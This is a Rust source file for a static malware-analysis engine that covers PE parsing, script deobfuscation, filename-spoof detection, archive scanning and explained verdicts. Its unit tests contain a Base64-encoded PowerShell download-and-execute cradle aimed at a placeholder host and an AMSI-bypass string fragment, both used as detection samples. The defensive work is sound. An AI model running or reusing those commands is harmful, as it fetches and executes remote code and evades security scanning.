//! # ZRay Engine
//!
//! Ultra-fast, zero-copy static analysis engine with an explainable
//! 4-profile "True-Cause" verdict matrix.
//!
//! Pipeline:
//! 1. `memmap2` zero-copy mapping ([`scan_file`]) or direct slice ([`scan_bytes`])
//! 2. Blake3 content hashing
//! 3. Zero-copy PE32/PE64 deconstruction (headers, Authenticode, Rich Header,
//!    section entropy, IAT) — [`pe`]
//! 4. Script / macro unpacking with recursive Base64 decoding — [`script`]
//! 5. SIMD multi-pattern behavioral matching — [`signatures`]
//! 6. 4-profile verdict matrix with plain-English explanations — [`matrix`]

pub mod archive;
pub mod error;
pub mod inflate;
pub mod lnk;
pub mod matrix;
pub mod pe;
pub mod registry_explain;
pub mod report;
pub mod rules;
pub mod script;
pub mod signatures;
pub mod sim;

use crate::error::{EngineError, Result};
use crate::matrix::EvalInput;
use crate::report::{FileFormat, ScanReport, ThreatVerdict};
use crate::script::{detect_script_type, unpack_script};
use crate::signatures::{
    behavior_label, derive_behaviors, extract_indicators, Behavior, PatternMatcher,
};
use memmap2::MmapOptions;
use std::collections::BTreeSet;
use std::fs::File;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::Instant;

/// Analyze an in-memory byte slice. `path` is optional context (used for
/// script-type detection and recorded in the report).
///
/// Never performs file I/O itself, so it is also the entry point used by
/// `zray test-verdicts` for simulated payloads.
pub fn scan_bytes(path: Option<PathBuf>, bytes: &[u8]) -> ScanReport {
    scan_bytes_inner(path, bytes, false)
}

/// Entry scan used *inside* an archive X-Ray pass: identical analysis, but
/// archive detection is skipped so nested containers cannot recurse.
pub(crate) fn scan_bytes_in_archive(path: Option<PathBuf>, bytes: &[u8]) -> ScanReport {
    scan_bytes_inner(path, bytes, true)
}

fn scan_bytes_inner(path: Option<PathBuf>, bytes: &[u8], in_archive: bool) -> ScanReport {
    let started = Instant::now();

    let blake3_hash = blake3::hash(bytes).to_hex().to_string();

    let matcher = PatternMatcher::global();
    let mut eicar = matcher.find_eicar(bytes);

    // --- PE deconstruction (zero-copy) -----------------------------------
    let pe_dec = if crate::pe::looks_like_pe(bytes) {
        crate::pe::analyze_pe(bytes)
    } else {
        None
    };

    // --- Script unpacking (Base64 / obfuscation) -------------------------
    let script_label = detect_script_type(path.as_deref(), bytes);
    let mut script_metadata = None;
    let mut unpacked_payload: Option<Vec<u8>> = None;
    if let Some(label) = script_label {
        let unpacked = unpack_script(label, bytes);
        script_metadata = Some(unpacked.metadata);
        if !unpacked.unpacked_payload.is_empty() {
            unpacked_payload = Some(unpacked.unpacked_payload);
        }
    }

    // --- SIMD multi-pattern behavioral match ------------------------------
    let mut behaviors: BTreeSet<Behavior> = BTreeSet::new();
    matcher.match_all(bytes, &mut behaviors);
    if let Some(payload) = &unpacked_payload {
        matcher.match_all(payload, &mut behaviors);
        if matcher.find_eicar(payload) {
            eicar = true;
        }
    }
    if eicar {
        behaviors.insert(Behavior::EicarTestString);
    }

    // Co-occurrence derivation (injection = thread + alloc/write, ...)
    derive_behaviors(&mut behaviors);

    // --- Phase 2: filename masks (RLO / double extension) -----------------
    let mut lnk_detail: Option<String> = None;
    if let Some(fname) = path
        .as_deref()
        .and_then(|p| p.file_name())
        .and_then(|n| n.to_str())
    {
        if name_has_rlo(fname) {
            behaviors.insert(Behavior::FilenameRloSpoofing);
        }
        if name_has_double_extension(fname) {
            behaviors.insert(Behavior::DoubleExtension);
        }
    }

    // --- Phase 2: .LNK shortcut bomb parser ------------------------------
    if crate::lnk::looks_like_lnk(bytes) {
        if let Some(details) = crate::lnk::inspect(bytes) {
            if let Some(reason) = &details.suspicious_reason {
                behaviors.insert(Behavior::LnkHiddenDownloader);
                lnk_detail = Some(format!(
                    "LNK target: {} {} ({reason})",
                    details.target, details.arguments
                ));
            }
        }
    }

    // --- Network / infrastructure indicators ------------------------------
    let mut indicators = signatures::NetworkIndicators::default();
    extract_indicators(bytes, &mut indicators);
    if let Some(payload) = &unpacked_payload {
        extract_indicators(payload, &mut indicators);
    }

    // --- Phase 2: in-memory archive X-Ray (zip/gzip/tar/7z/rar) -----------
    let archive_scan = if in_archive {
        None
    } else {
        let archive_name = path
            .as_deref()
            .and_then(|p| p.file_name())
            .and_then(|n| n.to_str())
            .unwrap_or("<memory>")
            .to_string();
        crate::archive::scan_archive(&archive_name, bytes, path.as_deref())
    };

    // --- Verdict matrix ---------------------------------------------------
    let file_format = match (&pe_dec, script_label) {
        (Some(d), _) => {
            if d.metadata.is_64bit {
                FileFormat::Pe64
            } else {
                FileFormat::Pe32
            }
        }
        (None, Some(label)) => FileFormat::Script(label.to_string()),
        (None, None) => FileFormat::RawBinary,
    };

    let eval = EvalInput {
        behaviors: &behaviors,
        urls: &indicators.urls,
        ips: &indicators.ips,
        onions: &indicators.onions,
        pe: pe_dec.as_ref().map(|d| &d.metadata),
        script: script_metadata.as_ref(),
        eicar,
    };
    let output = crate::matrix::evaluate(&eval);

    // --- Plain-English behavior list --------------------------------------
    let mut detected_behaviors: Vec<String> = behaviors
        .iter()
        .filter(|b| !b.is_marker())
        .map(|b| behavior_label(*b).to_string())
        .collect();
    if let Some(d) = &pe_dec {
        detected_behaviors.extend(d.iat_behaviors.iter().cloned());
    }
    if let Some(sm) = &script_metadata {
        if sm.decoded_base64_layers > 0 {
            detected_behaviors.push(format!(
                "Decoded {} Base64-encoded PowerShell/JScript payload layer(s)",
                sm.decoded_base64_layers
            ));
        }
        if sm.deobfuscated_fragments > 0 {
            detected_behaviors.push(format!(
                "Collapsed {} obfuscated string-concatenation / escape fragment(s)",
                sm.deobfuscated_fragments
            ));
        }
    }
    // Stable de-duplication preserving insertion order
    {
        let mut seen = BTreeSet::new();
        detected_behaviors.retain(|s| seen.insert(s.clone()));
    }

    let mut network_indicators: Vec<String> = Vec::new();
    network_indicators.extend(indicators.urls.iter().cloned());
    network_indicators.extend(indicators.ips.iter().cloned());
    network_indicators.extend(indicators.onions.iter().cloned());

    // --- Phase 2: merge the archive X-Ray outcome -------------------------
    let mut verdict = output.verdict;
    let mut exact_cause = output.exact_cause_summary;
    let mut archive_metadata = None;
    if let Some(scan) = archive_scan {
        let rank = |v: ThreatVerdict| match v {
            ThreatVerdict::MaliciousThreat => 5,
            ThreatVerdict::SuspiciousPacked => 4,
            ThreatVerdict::NoticeUnlicensedApp | ThreatVerdict::NoticeSystemOptimizer => 3,
            ThreatVerdict::CleanOpenSource => 2,
            ThreatVerdict::Clean => 1,
        };
        if rank(scan.verdict) > rank(verdict) {
            verdict = scan.verdict;
            exact_cause = scan.cause.clone();
        } else if !scan.report.entries.is_empty() {
            if verdict == ThreatVerdict::Clean {
                // Raw container bytes were clean; entry-driven verdict wins.
                verdict = scan.verdict;
                exact_cause = scan.cause.clone();
            } else {
                // Same severity (e.g. stored entries are visible in the raw
                // stream too): append the per-entry X-Ray breakdown so the
                // exact cause names every inner file.
                exact_cause.push(' ');
                exact_cause.push_str(&scan.cause);
            }
        }
        detected_behaviors.insert(
            0,
            format!(
                "Archive X-Ray ({}): {} entr{} analyzed in RAM{}",
                scan.report.format,
                scan.report.entries.len(),
                if scan.report.entries.len() == 1 {
                    "y"
                } else {
                    "ies"
                },
                if scan.report.bomb_detected {
                    " — anti-zip-bomb shield triggered"
                } else {
                    ""
                }
            ),
        );
        for e in scan
            .report
            .entries
            .iter()
            .filter(|e| {
                e.verdict != ThreatVerdict::Clean && e.verdict != ThreatVerdict::CleanOpenSource
            })
            .take(8)
        {
            detected_behaviors.push(format!(
                "Entry {} → {}: {}",
                e.name,
                e.verdict.label(),
                e.cause
            ));
        }
        archive_metadata = Some(scan.report);
    }
    if let Some(detail) = &lnk_detail {
        detected_behaviors.push(detail.clone());
    }

    // --- Hot-reloadable community rules (custom-rules.json) ---------------
    // Matches only ever raise the verdict and always explain themselves.
    if let Some(hit) = crate::rules::match_external(&blake3_hash, bytes) {
        detected_behaviors.insert(0, format!("Community rule {}: {}", hit.id, hit.label));
        if crate::rules::rank(hit.verdict) > crate::rules::rank(verdict) {
            verdict = hit.verdict;
            exact_cause = hit.label;
        }
    }
    // Stable de-duplication after insertions
    {
        let mut seen = BTreeSet::new();
        detected_behaviors.retain(|s| seen.insert(s.clone()));
    }

    ScanReport {
        target_path: path,
        file_size: bytes.len() as u64,
        blake3_hash,
        file_format,
        verdict,
        exact_cause_summary: exact_cause,
        detected_behaviors,
        matched_profiles: output.matched_profiles,
        network_indicators,
        pe_metadata: pe_dec.map(|d| d.metadata),
        script_metadata,
        archive_metadata,
        scan_duration_microseconds: started.elapsed().as_micros() as u64,
        served_from_cache: false,
    }
}

// ---------------------------------------------------------------------------
// Phase 2: filename mask detection
// ---------------------------------------------------------------------------

/// Bidi control characters used for Right-to-Left Override spoofing
/// (RLO/RLE/PDF/LRO + isolates).
fn name_has_rlo(name: &str) -> bool {
    name.chars()
        .any(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'))
}

const VISIBLE_EXTS: &[&str] = &[
    "pdf", "jpg", "jpeg", "png", "gif", "bmp", "ico", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
    "txt", "rtf", "mp3", "mp4", "wav", "avi", "mkv", "zip", "rar", "html", "htm", "json", "xml",
    "csv", "ini", "log", "md",
];
const EXECUTABLE_EXTS: &[&str] = &[
    "exe", "scr", "com", "bat", "cmd", "pif", "js", "jse", "vbs", "vbe", "wsf", "wsh", "ps1",
    "psm1", "msc", "msp", "lnk", "hta", "cpl", "reg",
];

/// `.pdf.exe` / `.jpg.scr` style masks: a harmless-looking extension
/// immediately followed by an executable one.
fn name_has_double_extension(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let mut parts = lower.rsplitn(3, '.');
    let real = parts.next().unwrap_or("");
    let visible = parts.next().unwrap_or("");
    EXECUTABLE_EXTS.contains(&real) && VISIBLE_EXTS.contains(&visible)
}

/// Above this size the scan reads a bounded head sample instead of mapping
/// the whole file — a multi-GB file must never make a scan look stuck.
const GIANT_FILE: u64 = 512 * 1024 * 1024;
/// Head-sample budget for giant files (bounded memory + bounded scan time).
const GIANT_HEAD: usize = 32 * 1024 * 1024;

/// Memory-map and analyze a file on disk (zero-copy).
pub fn scan_file(path: &Path) -> Result<ScanReport> {
    let meta = std::fs::metadata(path).map_err(|e| EngineError::Io {
        path: path.to_path_buf(),
        source: e,
    })?;
    // Only regular files: directories, FIFOs, sockets and devices are skipped
    // (opening a FIFO would block forever — a classic "scan stuck").
    if !meta.is_file() {
        return Err(EngineError::NotRegularFile(path.to_path_buf()));
    }

    // Empty files cannot be memory-mapped on all platforms — scan directly.
    if meta.len() == 0 {
        return Ok(scan_bytes(Some(path.to_path_buf()), b""));
    }

    let mut file = File::open(path).map_err(|e| EngineError::Io {
        path: path.to_path_buf(),
        source: e,
    })?;

    // Giant files: bounded head sample so the verdict returns immediately.
    if meta.len() > GIANT_FILE {
        let mut buf = vec![0u8; GIANT_HEAD];
        let mut filled = 0usize;
        while filled < buf.len() {
            match file.read(&mut buf[filled..]) {
                Ok(0) => break,
                Ok(n) => filled += n,
                Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(e) => {
                    return Err(EngineError::Io {
                        path: path.to_path_buf(),
                        source: e,
                    })
                }
            }
        }
        buf.truncate(filled);
        return Ok(scan_bytes(Some(path.to_path_buf()), &buf));
    }
    // SAFETY: the map is read-only and only borrowed for the duration of this
    // function; concurrent external modification degrades gracefully to a torn
    // read (scan still completes, verdict still explainable).
    let map = unsafe { MmapOptions::new().map(&file) }.map_err(|e| EngineError::MemoryMap {
        path: path.to_path_buf(),
        source: e,
    })?;
    Ok(scan_bytes(Some(path.to_path_buf()), &map))
}

/// Convenience: worst verdict of a set (used for exit codes / summary rows).
pub fn worst_verdict<'a>(
    reports: impl IntoIterator<Item = &'a ScanReport>,
) -> Option<ThreatVerdict> {
    use ThreatVerdict::*;
    let mut worst: Option<ThreatVerdict> = None;
    for r in reports {
        let rank = |v: ThreatVerdict| match v {
            MaliciousThreat => 5,
            SuspiciousPacked => 4,
            NoticeUnlicensedApp => 3,
            NoticeSystemOptimizer => 2,
            CleanOpenSource => 1,
            Clean => 0,
        };
        let better = match worst {
            None => true,
            Some(w) => rank(r.verdict) > rank(w),
        };
        if better {
            worst = Some(r.verdict);
        }
    }
    worst
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn scan_file_rejects_directories_and_specials() {
        let dir = std::env::temp_dir().join("zray-engine-notfile-test");
        let _ = std::fs::create_dir_all(&dir);
        let err = scan_file(&dir).expect_err("directory must not scan");
        assert!(matches!(err, EngineError::NotRegularFile(_)), "{err:?}");
    }

    #[test]
    fn giant_files_scan_from_a_bounded_head_sample() {
        // Sparse >512MB file: full mapping+scan would take a long time;
        // the head sample must return fast with a verdict.
        let p = std::env::temp_dir().join("zray-engine-giant-test.bin");
        let _ = std::fs::remove_file(&p);
        {
            let f = File::create(&p).expect("create");
            f.set_len(GIANT_FILE + 1).expect("sparse len");
            // Put a PE-ish marker inside the scanned head window.
            use std::io::Write;
            let mut f = f;
            f.write_all(b"MZ").unwrap();
        }
        let t = std::time::Instant::now();
        let rep = scan_file(&p).expect("giant scan completes");
        assert!(t.elapsed().as_secs() < 30, "giant scan took too long");
        assert!(rep.target_path.is_some());
        let _ = std::fs::remove_file(&p);
    }
    use crate::report::ThreatVerdict;

    #[test]
    fn open_source_binary_is_clean_opensource() {
        let bytes = sim::sim_open_source_binary();
        let report = scan_bytes(None, &bytes);
        assert_eq!(
            report.verdict,
            ThreatVerdict::CleanOpenSource,
            "{}",
            report.exact_cause_summary
        );
        assert!(report.pe_metadata.as_ref().unwrap().is_64bit);
        assert!(!report.pe_metadata.unwrap().authenticode_signed);
    }

    #[test]
    fn unlicensed_patcher_is_notice_not_virus() {
        let bytes = sim::sim_unlicensed_patcher();
        let report = scan_bytes(Some(PathBuf::from("activator.bat")), &bytes);
        assert_eq!(
            report.verdict,
            ThreatVerdict::NoticeUnlicensedApp,
            "{}",
            report.exact_cause_summary
        );
        assert!(report.exact_cause_summary.contains("NO data theft"));
    }

    #[test]
    fn optimizer_is_notice_not_virus() {
        let bytes = sim::sim_registry_optimizer();
        let report = scan_bytes(Some(PathBuf::from("tweak.ps1")), &bytes);
        assert_eq!(
            report.verdict,
            ThreatVerdict::NoticeSystemOptimizer,
            "{}",
            report.exact_cause_summary
        );
        assert!(report.exact_cause_summary.contains("No malicious behavior"));
    }

    #[test]
    fn trojanized_crack_is_malicious_threat() {
        let bytes = sim::sim_trojanized_crack();
        let report = scan_bytes(Some(PathBuf::from("game_crack.bat")), &bytes);
        assert_eq!(
            report.verdict,
            ThreatVerdict::MaliciousThreat,
            "{}",
            report.exact_cause_summary
        );
        assert!(report.exact_cause_summary.starts_with("CRITICAL THREAT"));
        assert!(report.exact_cause_summary.contains("licensing"));
    }

    #[test]
    fn eicar_is_detected() {
        let report = scan_bytes(None, &sim::sim_eicar());
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("EICAR"));
        assert!(report
            .detected_behaviors
            .iter()
            .any(|b| b.contains("EICAR")));
    }

    #[test]
    fn ransomware_is_malicious() {
        let report = scan_bytes(Some(PathBuf::from("encrypt.ps1")), &sim::sim_ransomware());
        assert_eq!(
            report.verdict,
            ThreatVerdict::MaliciousThreat,
            "{}",
            report.exact_cause_summary
        );
        assert!(
            report.exact_cause_summary.contains("Shadow Copy")
                || report.exact_cause_summary.contains("encrypt")
        );
    }

    #[test]
    fn cryptominer_is_malicious() {
        let report = scan_bytes(Some(PathBuf::from("mine.bat")), &sim::sim_cryptominer());
        assert_eq!(
            report.verdict,
            ThreatVerdict::MaliciousThreat,
            "{}",
            report.exact_cause_summary
        );
        assert!(report.exact_cause_summary.contains("mining pool"));
    }

    #[test]
    fn benign_text_is_clean() {
        let report = scan_bytes(None, &sim::sim_benign_text());
        assert_eq!(
            report.verdict,
            ThreatVerdict::Clean,
            "{}",
            report.exact_cause_summary
        );
    }

    #[test]
    fn base64_powershell_payload_is_unpacked() {
        // PowerShell -EncodedCommand of: "Invoke-Expression $env:TEMP\payload.ps1"
        let inner = "IEX (New-Object Net.WebClient).DownloadString('http://bad.example/x')";
        let utf16: Vec<u8> = inner.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        use base64::Engine;
        let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16);
        let script = format!("powershell.exe -NoP -NonI -W Hidden -Enc {b64}\n").into_bytes();
        let report = scan_bytes(Some(PathBuf::from("drop.ps1")), &script);
        assert!(
            report
                .script_metadata
                .as_ref()
                .unwrap()
                .decoded_base64_layers
                >= 1
        );
        // The decoded payload contains a URL + WebClient exfil primitive
        assert!(
            !report.network_indicators.is_empty(),
            "URL should surface after Base64 decode"
        );
    }

    #[test]
    fn string_concat_deobfuscation() {
        let script = b"$a = 'Amsi' + 'ScanBuffer'; $b = 'VirtualProtect'; echo done";
        let report = scan_bytes(Some(PathBuf::from("x.ps1")), script);
        // After collapsing 'Amsi'+'ScanBuffer' the AMSI marker must be visible,
        // and with VirtualProtect present the derived bypass behavior fires.
        assert!(
            report
                .matched_profiles
                .iter()
                .any(|p| matches!(p, crate::report::BehavioralProfile::MaliciousThreat(_)))
                || report.detected_behaviors.iter().any(|d| d.contains("AMSI")),
            "AMSI co-occurrence should fire after deobfuscation: {:?}",
            report.detected_behaviors
        );
    }
}
